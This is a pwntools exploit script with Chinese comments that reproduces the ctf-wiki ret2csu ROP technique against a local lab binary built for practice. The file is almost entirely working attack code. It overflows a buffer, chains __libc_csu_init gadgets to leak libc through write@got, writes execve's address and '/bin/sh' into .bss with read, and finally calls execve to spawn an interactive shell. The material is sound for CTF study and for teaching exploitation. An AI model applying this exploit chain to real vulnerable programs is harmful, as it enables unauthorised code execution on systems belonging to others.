#!/usr/bin/env python3
"""ret2csu（ctf-wiki 中级 ROP）：按 wiki 示例的三阶段方式复现。

背景
    x86-64 的函数参数走 rdi/rsi/rdx，而本题只有一个裸溢出，没有 pop rdi 一类
    gadget。老版本 glibc 的 __libc_csu_init 结尾留下两段可拼接的指令：

        gadget1  pop rbx ; pop rbp ; pop r12 ; pop r13 ; pop r14 ; pop r15 ; ret
        gadget2  mov rdx, r13 ; mov rsi, r14 ; mov edi, r15d
                 call [r12+rbx*8] ; add rbx,1 ; cmp rbx,rbp ; jne gadget2
                 add rsp,8 ; pop rbx..r15 ; ret

    令 rbx = 0、rbp = 1，gadget2 只调用一次 [r12]，随后进入收尾返回。
    于是 r12 = 被调函数的槽，r13→rdx、r14→rsi、r15d→edi——这正是 wiki 示例
    （hitcon level5）的寄存器分配，所以下面的 csu() 与 wiki 的写法一一对应。

靶场
    labs/ret2csu/{vuln.c, csu.S, build.sh}，64 位、非 PIE、NX on、无 canary。
    现代 glibc（2.34+）已删除 __libc_csu_init，故 csu.S 按 wiki 那代 gcc 的指令
    序列手工重建，gadget 机器码与真实老题一致；二进制不存在时脚本会自动编译。

三阶段（与 wiki 示例相同，只有地址不同）
    1. csu(0, 1, write_got, 8, write_got, 1, main)   -> write(1, write_got, 8)
    2. csu(0, 1, read_got, 16, scratch, 0, main)     -> read(0, scratch, 16)
       紧接着送入 p64(execve) + "/bin/sh\\0"
    3. csu(0, 1, scratch, 0, 0, scratch + 8, main)   -> execve(scratch + 8, 0, 0)

    单次调用的栈布局：
        [0x48 填充][gadget1][rbx][rbp][r12][r13][r14][r15][gadget2]
        [0x38 占位][下一次的返回地址]
    gadget2 收尾时先 add rsp,8 再弹 6 个寄存器，共吃掉 0x38 字节，之后才 ret。

注意
    .bss 起始的 0x404030 是 stdout@GLIBC_2.2.5 的 copy relocation，0x404040 是
    stdin；直接往 elf.bss() 写会把 stdout 指针冲掉，程序下一次 puts 就崩溃。
    因此暂存区取同一页内、.bss 之后的 0x404130（即 .bss + 0x100，脚本里动态计算并校验同页）。
    wiki 的 level5 里那块 bss 恰好是空白区，示例没有暴露这个坑。

运行：python src/exp_rop/ret2csu.py
"""

import subprocess
import time
from pathlib import Path

from pwn import ELF, context, flat, log, p64, process, u64

ROOT = Path(__file__).resolve().parents[2]
LAB = ROOT / "labs" / "ret2csu"
BIN = LAB / "ret2csu"
BUILD = LAB / "build.sh"

LIBC_PATH = "/lib/x86_64-linux-gnu/libc.so.6"

OFFSET = 0x48            # buf[0x40] + saved rbp
PAD_AFTER_CALL = 0x38    # gadget2 收尾：add rsp,8 + 6 个 pop
SCRATCH_OFFSET = 0x100   # 暂存区相对 .bss 起点的偏移，避开 stdout/stdin

# gadget 的机器码：按字节定位，不受编译器和加载地址变化影响
BYTES_POP = bytes.fromhex("5b5d415c415d415e415fc3")          # pop rbx..r15 ; ret
BYTES_CALL = bytes.fromhex("4c89ea4c89f64489ff41ff14dc")     # mov rdx,r13 ... call [r12+rbx*8]

BANNER = b"ret2csu: "

context.arch = "amd64"
context.bits = 64
context.log_level = "info"


def ensure_built() -> None:
    if BIN.exists():
        return
    log.info("靶场二进制不存在，先编译：%s", BUILD)
    subprocess.run(["bash", str(BUILD)], check=True)


def find_in_csu(elf: ELF, pattern: bytes, span: int = 0x80) -> int:
    """在 __libc_csu_init 内按机器码定位 gadget。"""
    base = elf.symbols["__libc_csu_init"]
    blob = elf.read(base, span)
    idx = blob.find(pattern)
    if idx < 0:
        raise RuntimeError(f"__libc_csu_init 里找不到 {pattern.hex()}，请检查目标构建")
    return base + idx


def main() -> None:
    ensure_built()
    elf = ELF(str(BIN), checksec=False)
    pop = find_in_csu(elf, BYTES_POP)
    call = find_in_csu(elf, BYTES_CALL)
    main_addr = elf.symbols["main"]
    scratch = elf.bss() + SCRATCH_OFFSET
    if scratch // 0x1000 != elf.bss() // 0x1000:
        raise RuntimeError("暂存区跨页了，换一个偏移")
    log.info("gadget1=%#x  gadget2=%#x  main=%#x  scratch=%#x",
             pop, call, main_addr, scratch)

    def csu(rbx: int, rbp: int, r12: int, r13: int, r14: int, r15: int, last: int) -> bytes:
        """一次 csu 调用（与 wiki 示例同名的辅助函数）。

        r12 = 被调函数槽，r13 -> rdx，r14 -> rsi，r15d -> edi。
        """
        return flat(
            b"A" * OFFSET,
            pop, rbx, rbp, r12, r13, r14, r15,
            call,
            b"B" * PAD_AFTER_CALL,
            last,
        )

    p = process(str(BIN))

    # ---- 阶段一：write(1, write@got, 8) 泄漏 libc ----
    p.recvuntil(BANNER)
    p.send(csu(0, 1, elf.got["write"], 8, elf.got["write"], 1, main_addr))
    leak = u64(p.recvn(8))
    log.success("write 真实地址 = %#x", leak)

    libc = ELF(LIBC_PATH, checksec=False)
    libc.address = leak - libc.symbols["write"]
    execve = libc.symbols["execve"]
    log.success("libc 基址 = %#x  execve = %#x", libc.address, execve)

    # ---- 阶段二：read(0, scratch, 16) 把 execve 地址和 "/bin/sh" 写进暂存区 ----
    p.recvuntil(BANNER)
    p.send(csu(0, 1, elf.got["read"], 16, scratch, 0, main_addr))
    time.sleep(0.2)      # 等 csu 里的 read 阻塞住，避免这 16 字节被上一层的 read 抢走
    p.send(p64(execve) + b"/bin/sh\x00")

    # ---- 阶段三：execve(scratch + 8, 0, 0) ----
    p.recvuntil(BANNER)
    p.send(csu(0, 1, scratch, 0, 0, scratch + 8, main_addr))
    p.interactive()


if __name__ == "__main__":
    main()
